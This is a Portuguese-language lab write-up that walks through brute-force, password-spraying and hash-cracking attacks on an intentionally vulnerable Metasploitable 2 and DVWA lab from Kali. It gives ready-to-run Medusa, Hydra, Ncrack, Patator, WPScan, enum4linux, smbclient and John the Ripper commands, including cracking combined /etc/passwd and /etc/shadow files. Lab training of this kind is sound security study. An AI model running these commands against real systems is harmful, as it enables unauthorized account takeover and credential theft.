#  Simulado de Ataques de Força Bruta (Kali Linux & Metasploitable 2)

##  Visão Geral

Este repositório existe com o intuito de maneira estruturada registrar todas as etapas de configuração, reconhecimento, enumeração, exploração e mitigação de ataques automatizados contra mecanismos de autenticação. O arquivo .md vem de forma a registar cada fase dos cenários reais de infraestrutura corporativa mal configurada, explorando vetores clássicos em serviços de rede dentre outros.\
\
###################################################################################

## 1. Fundamentos Teóricos de Ataques de Credenciais

Antes da execução prática, é essencial distinguir as metodologias utilizadas em auditorias de autenticação:

* Brute Force (Força Bruta Pura / Dicionário): Testa exaustivamente combinações de usuários e senhas (via listas ou geração incremental) contra um único alvo ou conta. Gera alto volume de tráfego e dispara alertas de *Account Lockout* rapidamente.

* Password Spraying (Pulverização de Senhas): Técnica horizontal que testa uma única senha comum (ex: `Empresa@2026`, `Mudar123`) contra vários usuários antes de avançar para a próxima senha. Evita o bloqueio de contas em ambientes Active Directory/Samba.

* Credential Stuffing (Preenchimento de Credenciais): Utiliza pares exatos de `usuário:senha` obtidos em vazamentos de dados (*data breaches*) anteriores para testar o acesso em outros serviços, explorando o hábito de reutilização de senhas pelos usuários.

###################################################################################

## 2. Provisionamento do Ambiente de Laboratório

O ambinete de testes foi construído no Oracle VirtualBox utilizando o modo de rede Host-Only Adapter (`vboxnet0`), garantindo comunicação bidirecional exclusiva entre a estação de auditoria e o servidor alvo, sem exposição à internet.

### Topologia de Rede

| Máquina Virtual | Sistema Operacional | Função no Lab | Interface de Rede |  | 
| ----- | ----- | ----- | ----- | ----- | 
| Atacante | Kali | Estação Red Team / Auditoria | `eth0` (Host-Only) |  | 
| Alvo | Metasploitable 2 | Servidor Corporativo Legado / Vulnerável | `eth0` (Host-Only) |  | 

## 3. Reconhecimento e Alcance do Alvo

Com ambas as VMs iniciadas e com a confirmação que uma possui acesso a outra,  mapeamos os serviços ativos no Metasploitable 2 utilizando o Nmap.

### Passo 3.1: Verificação de Conectividade e Descoberta

```
# Verificar IP local no (VM Kali)
ip a show eth0

# Testar conectividade ICMP (VM Alvo)
ping -c 3 192.168.56.102

```

### Passo 3.2: Enumeração de Portas e Serviços

```
# Varredura de versões e scripts padrão nas portas de interesse
nmap -sV -sC -p 21,22,80,139,445 192.168.56.102

```

Resultados Relevantes Obtidos:

* `21/tcp open ftp vsftpd 2.3.4` — Serviço FTP ativo sem criptografia.

* `22/tcp open ssh OpenSSH 4.7p1` — Serviço SSH ativo.

* `80/tcp open http Apache httpd 2.2.8` — Servidor web hospedando o DVWA (`/dvwa`).

* `139/tcp & 445/tcp open netbios-ssn / microsoft-ds Samba smbd 3.X` — Compartilhamento SMB habilitado.

## 4. Engenharia e Criação de Wordlists

Para maior eficinecia o processo de levantamento de credenciais depende diretamente da qualidade das wordlists. Além das listas nativas do Kali  (localizadas em `/usr/share/wordlists/`)

### Passo 4.1: Lista de arquivos de usuários e senhas 

```
mkdir -p wordlists

#user
cat << 'EOF' > wordlists/users.txt
root
admin
user
msfadmin
service
postgres
guest
EOF

#senha
cat << 'EOF' > wordlists/passwords.txt
123456
admin
password
msfadmin
service
toor
12345678
postgres
EOF

```

### Passo 4.2: Geração Automatizada de Wordlists (`Crunch` e `CeWL`)

Para cenários onde há um padrão corporativo conhecido (ex: prefixo + ano) ou palavras-chave extraídas do próprio site da empresa:

```
# Gerando senhas baseadas em padrão com Crunch
crunch 9 9 -t Admin202% -o wordlists/custom_crunch.txt

# Extraindo palavras-chave diretamente da aplicação web alvo com CeWL
cewl http://192.168.56.102/dvwa/ -d 2 -m 5 -w wordlists/custom_cewl.txt

```

## 5. Força Bruta em Serviços de Rede (FTP) com Medusa

O Medusa é um auditor de login paralelo, modular e extremamente rápido. Neste cenário, testamos a resistência do serviço FTP (`vsftpd`) contra tentativas automatizadas de autenticação.

### Comando Executado

```
medusa -h 192.168.56.102 -U wordlists/users.txt -P wordlists/passwords.txt -M ftp -t 4 -f

```

### Anatomia dos Parâmetros

* `-h`: Endereço IP do host alvo (`192.168.56.102`).

* `-U`: Caminho para o arquivo contendo a lista de usuários.

* `-P`: Caminho para o arquivo contendo a lista de senhas.

* `-M`: Módulo do protocolo a ser atacado (`ftp`).

* `-t 4`: Número de *threads* simultâneas (conexões paralelas).

* `-f`: Interrompe a execução para um usuário assim que a primeira senha válida for encontrada.

### Resultado e Validação

O Medusa identificou múltiplas credenciais válidas (`ACCOUNT FOUND`):

* `msfadmin : msfadmin`

* `service : service`

* `postgres : postgres`

Validação manual via cliente FTP:

```
ftp 192.168.56.102
msfadmin | senha: msfadmin -> 230 Login successful.

```

## 6. Ataques em Formulários de Login Web (DVWA)

Aplicações web exigem análise prévia da requisição HTTP (`POST` ou `GET`), identificação dos nomes dos campos no formulário HTML, gerenciamento de *cookies* de sessão e definição da mensagem de erro retornada pelo servidor.

### Preparação do Alvo (DVWA)

1. Acessar `http://192.168.56.102/dvwa/` no navegador do Kali (credenciais padrão do DVWA: `admin` / `password`).

2. Na aba DVWA Security, alterar o nível de segurança para Low e clicar em Submit.

3. Inspecionar o formulário da aba Brute Force (`/dvwa/vulnerabilities/brute/`) ou a tela de login (`/dvwa/login.php`), observando os parâmetros enviados (`username`, `password`, `Login`) e o valor do cookie `PHPSESSID`.

### Execução com Medusa (Módulo `web-form`)

```
medusa -h 192.168.56.102 -U wordlists/users.txt -P wordlists/passwords.txt \
-M web-form -m FORM:"/dvwa/login.php" -m FORM-DATA:"post?username=&password=&Login=Login" \
-m DENY-SIGNAL:"Login failed" -t 4

```

* `FORM`: Caminho relativo da página que processa o login.

* `FORM-DATA`: Método HTTP (`post` ou `get`) seguido pelos campos do formulário (`username` e `password` vazios para preenchimento dinâmico pelo Medusa).

* `DENY-SIGNAL`: String presente no corpo da resposta HTML que indica falha de autenticação.

Resultado: Credencial `admin:password` identificada com sucesso.

## 7. Ataque em Cadeia: Enumeração SMB, Password Spraying e Smbclient

Neste caso vamos simular um ambiente mal configurado onde o protocolo SMB (Server Message Block) permite consultas anônimas, possibilitando encadear três etapas clássicas de intrusão:

### Etapa 7.1: Enumeração de Usuários via SMB (`enum4linux`)

Antes de tentar qualquer senha, extraímos os usuários reais cadastrados no sistema alvo através de *RID Cycling*:

```
# Enumerando usuários e compartilhamentos no servidor Samba
enum4linux -U 192.168.56.102 | grep "user:"

# Salvando apenas os nomes de usuários limpos em uma nova wordlist
enum4linux -U 192.168.56.102 | grep "user:" | cut -d "[" -f2 | cut -d "]" -f1 > wordlists/smb_users.txt

```

### Etapa 7.2: Password Spraying com Medusa

De posse da lista real de usuários (`smb_users.txt`), aplicamos Password Spraying testando uma única senha fraca contra todos os usuários simultaneamente (evitando bloqueio de contas por excesso de tentativas individuais):

```
# Pulverizando a senha 'msfadmin' contra todos os usuários enumerados via módulo smbnt
medusa -h 192.168.56.102 -U wordlists/smb_users.txt -p "msfadmin" -M smbnt -t 2

```

### Etapa 7.3: Validação e Acesso aos Compartilhamentos com `smbclient`

Com a credencial validada (`msfadmin:msfadmin`), utilizamos o `smbclient` para listar e acessar os diretórios compartilhados na rede:

```
# 1. Listar todos os compartilhamentos disponíveis no servidor
smbclient -L //192.168.56.102 -U msfadmin

# 2. Conectar ao compartilhamento 'tmp' com privilégios do usuário comprometido
smbclient //192.168.56.102/tmp -U msfadmin

# Comandos internos após conectar ao prompt smb: \>
# ls          -> Listar arquivos remotos
# get <arq>   -> Baixar arquivo para a máquina atacante
# put <arq>   -> Enviar arquivo para o servidor alvo

```

## 8. Arsenal Complementar no Kali 

Além do Medusa, o ecossistema do Kali oferece ferramentas especializadas que foram exploradas para diferentes contextos de auditoria:

### 1. Hydra (`THC-Hydra`)

Extremamente versátil para protocolos de rede e formulários web complexos que exigem manipulação de cookies de sessão:

```
# Exemplo de ataque em formulário HTTP POST com Cookie de sessão
hydra -L wordlists/users.txt -P wordlists/passwords.txt 192.168.56.102 \
http-post-form "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:F=Login failed" \
-H "Cookie: PHPSESSID=abc123def456; security=low"

```

### 2. Ncrack

Ferramenta de auditoria de autenticação desenvolvida pelo projeto Nmap, ideal para serviços como RDP, SSH e SMB com controle refinado de temporização:

```
ncrack -p 22 -U wordlists/users.txt -P wordlists/passwords.txt 192.168.56.102

```

### 3. Patator

Ferramenta escrita em Python com alta granularidade para filtrar respostas HTTP por tamanho (size), código de status ou expressão regular:

```
patator http_fuzz url=http://192.168.56.102/dvwa/login.php method=POST \
body='username=FILE0&password=FILE1&Login=Login' \
0=wordlists/users.txt 1=wordlists/passwords.txt -x ignore:fgrep='Login failed'

```

### 4. WPScan

Auditor especializado em WordPress, capaz de enumerar usuários via REST API e realizar ataques de força bruta otimizados via `xmlrpc.php` ou `wp-login.php`:

```
wpscan --url http://alvo-wordpress.local --enumerate u --passwords wordlists/passwords.txt

```

### 5. John the Ripper

Utilizado na fase de pós-exploração para quebra offline de hashes extraídos de arquivos `/etc/shadow`, SAM ou dumps de bancos de dados:

```
# Combinando /etc/passwd e /etc/shadow e quebrando via wordlist
unshadow passwd.txt shadow.txt > hashes_linux.txt
john --wordlist=/usr/share/wordlists/rockyou.txt hashes_linux.txt
john --show hashes_linux.txt

```

